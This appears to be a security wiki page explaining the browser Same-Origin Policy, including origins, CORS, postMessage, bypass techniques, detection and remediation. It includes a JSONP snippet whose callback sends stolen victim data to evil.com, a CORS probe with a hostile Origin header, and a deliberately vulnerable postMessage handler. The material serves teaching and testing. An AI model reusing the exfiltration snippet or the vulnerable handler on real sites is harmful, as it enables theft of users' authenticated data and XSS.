# Same Origin Policy

The Same-Origin Policy (SOP) is the foundational security boundary of the web browser. It restricts how a document or script loaded from one **origin** can interact with resources from another origin. Without SOP, a malicious page could silently read your webmail, banking session, or internal intranet in the background of any tab. SOP is enforced by the browser (not the server), it applies to scripted access, and almost every web attack class is, at some level, a story about SOP being enforced, bypassed, or deliberately relaxed via [[Cross-Origin-Resource-Sharing-(CORS)]].

## What is an "origin"?

An origin is the tuple **(scheme, host, port)**. Two URLs are same-origin only if all three match exactly. The path, query string, and fragment are irrelevant.

```text
Base URL:  https://www.victim.com:443/app/index.html

URL                                   Same origin?  Why
https://www.victim.com/app/other      YES           scheme+host+port match (443 implicit)
https://www.victim.com/data?id=1      YES           path/query ignored
http://www.victim.com/app             NO            scheme differs (http vs https)
https://victim.com/app                NO            host differs (no www)
https://www.victim.com:8443/app       NO            port differs
https://api.victim.com/app            NO            host differs (subdomain)
```

## What SOP restricts (and what it does not)

SOP governs **scripted, cross-origin *read* access**, not the ability to send requests.

Restricted (blocked across origins):

- Reading another origin's DOM (e.g. `iframe.contentWindow.document`).
- Reading the response body of a cross-origin `XMLHttpRequest` / `fetch` (unless CORS allows it).
- Reading cookies, `localStorage`, `sessionStorage`, and `IndexedDB` of another origin.
- Reading pixels from a cross-origin `<canvas>` (the canvas becomes "tainted").

**Not** restricted (allowed cross-origin by design — a huge attack surface):

- **Sending** requests: `<form>` submissions, `<img>`, `<script>`, `<link>`, `fetch(...)` all fire cross-origin. The browser just won't let script *read* the response. This "write-but-no-read" gap is exactly what [[Cross-site-Request-Forgery-(CSRF-XSRF)]] abuses.
- Embedding cross-origin resources: `<img src>`, `<script src>`, `<link href>` (CSS), `<iframe src>`.
- Top-level navigation.

## Relationship to other mechanisms

| Mechanism | Relationship to SOP |
| --- | --- |
| **[[Cross-Origin-Resource-Sharing-(CORS)]]** | A controlled way for a server to *relax* SOP and grant cross-origin read access. Misconfiguration re-opens the hole SOP closes. |
| **Content Security Policy (CSP)** | Independent layer; restricts *which* origins content may load from / execute, mitigating [[Cross-Site-Scripting(XSS)]]. Complements SOP rather than enforcing it. |
| **`postMessage`** | The sanctioned channel for *cross-origin* `window` communication. Safe only if both sender and receiver validate `event.origin` / `targetOrigin`. |
| **Cookies (`SameSite`)** | Cookie scoping is by domain, not SOP origin; `SameSite` attributes are the real defence against cross-site cookie attachment. |
| **CSRF tokens** | Compensate for SOP allowing cross-origin *sends*. |

## Common bypass / weakening surfaces (offensive view)

When testing, look for ways an attacker regains cross-origin read access that SOP should have denied:

- **CORS misconfiguration** — origin reflection or `null` allowed with credentials. Test:

```bash
curl -s -I -H "Origin: https://evil.com" https://api.victim.com/me | grep -i access-control
```

- **JSONP endpoints** — `<script src>` is exempt from SOP, so a JSONP API returns executable JS containing the data, readable by any origin:

```html
<!-- evil.com reads victim JSON despite SOP, via a callback -->
<script>
  function steal(data){ navigator.sendBeacon('https://evil.com/c', JSON.stringify(data)); }
</script>
<script src="https://api.victim.com/userinfo?callback=steal"></script>
```

- **`document.domain` relaxation (legacy)** — two pages under a shared parent domain (e.g. `a.victim.com` and `b.victim.com`) can both set `document.domain = "victim.com"` to become same-origin. Deprecated/being removed, but where present it lets a compromised subdomain reach a sibling.
- **Insecure `postMessage` listeners** — a handler that does not check `event.origin` accepts messages from any site, effectively leaking a cross-origin channel:

```javascript
// VULNERABLE: no origin check -> any page can drive this handler
window.addEventListener('message', e => {
  document.getElementById('out').innerHTML = e.data;   // also DOM XSS
});
```

- **`crossorigin`/CORS-enabled `<canvas>` and subresource leaks**, XSSI (cross-site script inclusion), and DNS-rebinding attacks that make a foreign host appear same-origin.

## Impact of getting SOP wrong

Bypassing or over-relaxing SOP lets an attacker read authenticated data, exfiltrate tokens/session material, and pivot into full account takeover or [[Cross-site-Request-Forgery-(CSRF-XSRF)]] on state-changing actions.

## Detection (blue team)

- Inventory JSONP endpoints and callbacks; they are read-anywhere by design.
- Monitor `Access-Control-Allow-Origin` responses that reflect arbitrary origins.
- Review all `window.addEventListener('message', ...)` handlers for missing `event.origin` validation.
- Alert on any use of `document.domain` assignment in first-party JS.

## Remediation / secure configuration

- Prefer CORS with a strict allowlist over any SOP-weakening trick; never reflect `Origin`.
- Replace JSONP with CORS-controlled JSON APIs; if JSONP must stay, do not expose sensitive/authenticated data through it.
- In every `postMessage` receiver, validate `event.origin` against an allowlist and validate `event.data` shape; always specify an explicit `targetOrigin` when sending (never `*` for secrets).
- Avoid `document.domain`; use `postMessage` for cross-subdomain communication instead.
- Enforce `SameSite=Lax`/`Strict` cookies and CSRF tokens so SOP-permitted cross-origin *sends* cannot forge actions.
- Deploy CSP as a complementary layer to constrain script/resource origins.

## References

- MDN Web Docs — Same-origin policy
- PortSwigger Web Security Academy — Same-origin policy (SOP)
- W3C / WHATWG — HTML Standard: origins
- OWASP — HTML5 Security Cheat Sheet

## Related
- [[Cross-Origin-Resource-Sharing-(CORS)]] — controlled relaxation of SOP
- [[Cross-Site-Scripting(XSS)]] — XSS executes in-origin, bypassing SOP protections
- [[Cross-site-Request-Forgery-(CSRF-XSRF)]] — CSRF abuses SOP's allowance to send cross-origin requests
- [[Crypto-and-Configuration/HTTP-Security-Response-Headers/HTTP-Security-Response-Headers|HTTP Security Response Headers]] — CSP and related header defences
- [[Web-Application-Penetration-Test]] — web testing hub
